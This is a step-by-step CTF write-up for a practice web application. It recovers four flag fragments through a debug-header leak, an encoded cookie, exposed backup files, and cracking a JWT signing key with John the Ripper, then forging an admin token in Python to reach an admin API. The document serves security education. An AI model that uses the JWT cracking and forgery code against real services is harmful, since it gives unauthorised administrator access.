# The Dark Web — CTF Writeup

By: a detailed step-by-step walkthrough

## Challenge Overview

The challenge is built around the idea that the **Master Key** is split into 4 Fragments, each hidden behind a different vulnerability or security flaw inside the target web application:

| Fragment | Hiding place |
|---|---|
| Fragment 1 | Information leak via Debug Mode |
| Fragment 2 | A cookie disguised as tracking data |
| Fragment 3 | Admin data exposed via the Admin API |
| Fragment 4 | Old backup files forgotten on the server |

Final flag format:

```
CyberHx{fragment1_fragment2_fragment3_fragment4}
```

Target: `https://shadowarms-ctf-ruby.vercel.app`

---

## Step 0: Setting up the Kali environment

```bash
mkdir -p ~/ShadowArms
cd ~/ShadowArms
```

**Command explanation:**
- `mkdir`: creates a new directory.
- `-p`: creates all intermediate directories in the path if they don't already exist, and doesn't throw an error if the directory already exists.
- `cd`: enters the directory.

Then we store the target URL in an environment variable to make writing later commands easier:

```bash
TARGET="https://shadowarms-ctf-ruby.vercel.app"
```

And we confirm the site is up:

```bash
curl -I "$TARGET"
```

- `curl`: a tool for sending HTTP requests from the terminal.
- `-I`: requests only the Headers (a HEAD request) without downloading the page content — enough to confirm the server is up and responding.

---

## Fragment 1 — Leak via Debug Mode

### The idea behind this part
Some applications accidentally leave "Debug Mode" enabled in production. This mode is meant to help developers trace errors, but if left on it can expose sensitive information such as:
- Internal variable names.
- Server configuration.
- Cache references.
- System architecture information.

### How we knew the fragment was here
The challenge hint explicitly stated that "some employees left Debug Mode enabled." This points directly to checking any status/health-check Endpoint, since these are usually the first place Debug gets turned on.

### The command
```bash
curl -s \
 -H "X-Debug-Token: shadownet" \
 "$TARGET/api/status?debug=true"
```

**Explanation of each part of the command:**

| Part | Function |
|---|---|
| `curl` | sends the HTTP request |
| `-s` | Silent mode — hides the progress bar and unnecessary connection details |
| `-H "X-Debug-Token: shadownet"` | adds a custom header that enables access to Debug information — guessed/discovered as part of the challenge |
| `?debug=true` | a URL parameter asking the server to enable showing extra debug data in the response |

![Running the debug-token curl request against /api/status and receiving the internal debug JSON](images/01-fragment1-debug-curl.jpg)

### Result and extracting the Fragment
The API response included this field:
```json
"cache_ref": "aW50ZXJuYWxfNjJkMw=="
```
This value is in **Base64** (noticeable from the trailing `==`, a distinctive sign of Base64 encoding).

Decode it:
```bash
echo "aW50ZXJuYWxfNjJkMw==" | base64 -d
```
Result:
```
internal_62d3
```

**How did we know this result actually contains a flag fragment?**
The text `internal_` is just a descriptive prefix, while the suffix `62d3` is the actual distinctive value (hex-like, 4 characters) that matches the format of the fragments in this challenge.

> **Fragment 1 = `62d3`**

---

## Fragment 2 — Disguised Session Cookies

### The idea behind this part
The hint says: *"The session cookies are dressed up as tracking data"* — meaning the site uses a cookie whose visible appearance suggests it's just a tracking cookie, but its real content is tied to the user's session.

Cookies are small pieces of data the browser stores and automatically sends with every request to the server, usually used to track session state or user preferences.

### How we knew the fragment was here
The hint points directly to inspecting cookies rather than anywhere else — specifically a cookie with an innocent-looking name that actually carries real session data.

### Steps to get there
1. Open the site in your browser.
2. Press `F12` to open developer tools.
3. From the **Application** tab, select **Cookies** from the sidebar.
4. Select the site's domain.
5. Look for a cookie with a name resembling a tracking cookie: `_cfuid`.

![DevTools Application tab showing the site's cookies, including the disguised _cfuid cookie and its hex-looking value](images/02-fragment2-cookie-devtools.jpg)

### Value and extraction
The value found:
```
6332567a633139694d444d31
```
This value consists only of `0-9a-f` characters, which indicates it is **Hexadecimal**. Decoding it requires two consecutive stages.

**Stage 1 — Hex Decode:**
```bash
echo -n '6332567a633139694d444d31' | xxd -r -p
```
Result:
```
c2Vzc19iMDM1
```

**Tool explanation:**
- `xxd`: a tool for converting between binary data and Hex, and back.
- `-r`: Reverse — converts from Hex back to the original data (instead of the default direction).
- `-p`: "plain" format — handles a continuous Hex string without columns or extra formatting.

**Stage 2 — Base64 Decode:** the result from stage one (`c2Vzc19iMDM1`) looks like Base64 (regular letters and digits with no special characters), so we decode it:
```bash
echo -n 'c2Vzc19iMDM1' | base64 -d
```
Final result:
```
sess_b035
```

> **Fragment 2 = `b035`** (same logic as Fragment 1: `sess_` is a descriptive prefix, and `b035` is the actual value)

---

## Fragment 3 — Admin API and JWT

### The idea behind this part
This part is related to admin privileges. A core concept here is **JWT (JSON Web Token)**: a token used to carry data tied to a user's identity and permissions between client and server. Some systems verify this token's signature before accepting the data encoded inside it — and if that verification is weak or can be tampered with, higher privileges (such as Admin) can be impersonated.

### Step 1 — Open the site and enable Network logging

Open the site in your browser: [The Dark Web / ShadowArms Market](https://shadowarms-ctf-ruby.vercel.app)

Then:
1. Press `F12` to open developer tools.
2. Open the **Network** tab.
3. Enable **Preserve log** (so requests aren't cleared when navigating between pages).
4. **Refresh** the page.

### Step 2 — Look for a request containing a JWT

From the Network tab:
1. Select the **Fetch/XHR** filter.
2. Watch the requests that appear.
3. Open the requests related to `login`, `auth`, `session`, or `api`.
4. Open the **Headers** tab and look for any of:
   - `Authorization`
   - `auth_token`
   - `Bearer`
   - `Set-Cookie`
5. Open the **Response** tab and check whether the server returned a token.

![Browser DevTools Network tab showing the init-session request's response headers, with an auth_token JWT visible](images/03-fragment3-network-jwt.jpg)

### Step 3 — Recognizing the shape of a JWT

If you find a token that looks like this:

```
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.
eyJ1c2VyIjoiYWRtaW4iLCJyb2xlIjoiYnV5ZXIifQ.
SIGNATURE
```

Then this is a **JWT**. Its distinctive feature is that it's made of 3 parts separated by dots `.`:
- **Header** (first part): specifies the algorithm and token type.
- **Payload** (middle part): carries user data (such as `user` and `role`).
- **Signature** (last part): a signature that verifies the token's integrity.

### Cracking the JWT signing key with John the Ripper

Since the token is signed with the HMAC-SHA256 algorithm, we can try to crack the secret key used for signing via a wordlist attack.

**1. Save the token to a text file:**
```bash
echo "<the full token>" > jwt.txt
```

**2. Decompress the rockyou.txt wordlist if it isn't already:**
```bash
sudo gunzip -k /usr/share/wordlists/rockyou.txt.gz 2>/dev/null
```

**3. Start cracking with john:**
```bash
john jwt.txt --wordlist=/usr/share/wordlists/rockyou.txt --format=HMAC-SHA256
```

Command explanation:
- `john`: the John the Ripper tool for cracking passwords/keys.
- `--wordlist=...`: specifies the wordlist used for the attempts.
- `--format=HMAC-SHA256`: specifies the type of signature to crack (same algorithm used to sign the JWT).

![Terminal running John the Ripper against the saved JWT, cracking the HMAC-SHA256 signing key to reveal shadow2003](images/04-fragment3-john-cracking.jpg)

Result: john found the secret key within seconds:
```
shadow2003
```

### Forging a valid Admin token and requesting /api/admin

Once we know the secret key, we can craft a new token signed with the same key, but with Admin privilege data:

```bash
export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:$PATH"
ADMIN_TOKEN=$(/usr/bin/python3 -c "
import base64, json, hmac, hashlib, time

def b64u(data):
    if isinstance(data, str):
        data = data.encode()
    return base64.urlsafe_b64encode(data).rstrip(b'=').decode()

hdr = {'alg': 'HS256', 'typ': 'JWT'}
pay = {'user': 'admin', 'role': 'admin', 'level': 5, 'iat': int(time.time()), 'exp': int(time.time()) + 86400}
h = b64u(json.dumps(hdr, separators=(',', ':')))
p = b64u(json.dumps(pay, separators=(',', ':')))
msg = f'{h}.{p}'.encode()
sig = hmac.new(b'shadow2003', msg, hashlib.sha256).digest()
print(f'{h}.{p}.{b64u(sig)}')
")

curl -s -i -H "Authorization: Bearer $ADMIN_TOKEN" \
  https://shadowarms-ctf-ruby.vercel.app/api/admin
```

Command explanation:
- `b64u`: a function that converts data to URL-safe Base64 without `=` padding (the standard JWT encoding).
- `hdr` and `pay`: the new Header and Payload, with `role: admin` and `level: 5` privileges.
- `hmac.new(b'shadow2003', msg, hashlib.sha256)`: signs the message with the same secret key that was cracked.
- Result: a valid, correctly signed JWT, even though it was crafted manually rather than actually issued by the server.

![Terminal building the forged admin JWT in Python and sending it to /api/admin](images/05-fragment3-forge-admin-token.jpg)

When this token was sent to `/api/admin`, the response was:

```
HTTP/2 200
...
{"panel":"admin","access":"granted","users_online":47,"total_orders":8923,"revenue_btc":13372.5,"_system":{"version":"2.0.3-internal","master_key":"30653237","last_audit":"2003-10-28","db_status":"healthy"}}
```

![Full /api/admin response headers and JSON body, showing access granted and the master_key field](images/06-fragment3-admin-response.jpg)

And here, the same value `master_key: 30653237` appeared, which decodes to `0e27` as in the next step.

### Extraction
The value `30653237` consists only of hex characters, so it's Hexadecimal:
```bash
echo -n '30653237' | xxd -r -p
```
Result:
```
0e27
```

> **Fragment 3 = `0e27`**

### Lessons learned from this part
- An API may expose data that's not visible in the site's UI.
- User privileges are tied to two mechanisms: **Authentication** (verifying identity) and **Authorization** (verifying permission).
- The importance of distinguishing between a JWT's actual data and its Signature when analyzing its security.
- Handling Hex-encoded values.

---

## Fragment 4 — Old Backups

### The idea behind this part
The hint: *"Old backups haven't been deleted"* — meaning there are old backup files still accessible on the server. This is a very common security mistake, since backup files can contain:
- Complete user data.
- Internal system configuration.
- Database copies.
- Sensitive information never meant to be made public.

### How we knew the fragment was here
An additional hint in the challenge pointed directly to two paths to guess/check:
```
/backup/db.sql.bak
/.old/export.csv
```

### Step 1: Accessing the SQL Backup file
```bash
curl -s \
 -H "Authorization: Bearer YOUR_ADMIN_TOKEN" \
 -H "X-Debug-Token: shadownet" \
 "$TARGET/backup/db.sql.bak"
```
(replace `YOUR_ADMIN_TOKEN` with the token obtained in the Fragment 3 step)

This file is an SQL Dump of the database, and it contains an important comment that pointed us to the next step:
```sql
-- NOTE: Full order history exported to /.old/export.csv
-- NOTE: Archive contains 8923 records
-- WARNING: Contains PII - handle with care
```

### Step 2: Accessing the CSV file
```bash
curl -s \
 -H "Authorization: Bearer YOUR_ADMIN_TOKEN" \
 -H "X-Debug-Token: shadownet" \
 "$TARGET/.old/export.csv"
```

![Terminal output of the /.old/export.csv request, listing order records including the ORD-00007 row with its shipping_hash](images/07-fragment4-backup-csv.jpg)

The file's columns:
```
order_id,user_id,product_id,amount_btc,status,shipping_hash,date
```

The important column here is `shipping_hash`. Checking the records, a distinctive record was found:
```
ORD-00007
```
with a `shipping_hash` value of:
```
35326230
```

### Extraction
This value is Hexadecimal too:
```bash
echo -n '35326230' | xxd -r -p
```
Result:
```
52b0
```

> **Fragment 4 = `52b0`**

### Important note about this part
The SQL file also contained an `admin_hash` value, but the mere presence of a hash inside a backup **doesn't automatically mean** it's part of the Master Key. You must rely on context (hints, comments inside the files, columns directly relevant to the challenge's theme) to identify the correct value — and here, the `shipping_hash` tied to the distinctive record `ORD-00007` was indeed the intended one.

---

## Assembling the Four Fragments and the Final Flag

| Fragment | Source | Extracted value |
|---|---|---|
| Fragment 1 | Debug API (`cache_ref`) | `62d3` |
| Fragment 2 | Session Cookie (`_cfuid`) | `b035` |
| Fragment 3 | Admin API (`master_key`) | `0e27` |
| Fragment 4 | Backup CSV (`shipping_hash`) | `52b0` |

Applying the format given in the challenge description:
```
CyberHx{fragment1_fragment2_fragment3_fragment4}
```

**Final flag:**
```
CyberHx{62d3_b035_0e27_52b0}
```

---

## Summary of skills used in this challenge

1. **Discovering information via custom Headers** and enabling Debug modes.
2. **Analyzing cookies** and distinguishing real functional cookies from ones disguised as tracking data.
3. **Inspecting admin API endpoints**, finding and cracking a JWT's signing key, and forging a privileged token.
4. **Discovering forgotten backup files** (common paths like `/backup/`, `/.old/`).
5. **Multi-layer decoding**: Base64 and Hexadecimal, and telling the two apart from the shape of the text.
